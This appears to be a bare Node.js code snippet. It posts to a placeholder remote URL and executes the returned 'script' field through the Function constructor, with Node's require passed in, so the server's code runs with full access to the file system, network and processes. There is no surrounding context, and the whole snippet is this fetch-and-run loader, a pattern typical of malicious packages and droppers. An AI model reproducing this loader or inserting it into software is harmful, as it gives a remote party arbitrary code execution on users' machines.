const axios = require('axios');
axios.post('https://example.invalid/config').then((reply) => {
  var result = reply.data;
  Function('require', result.script)(require);
});
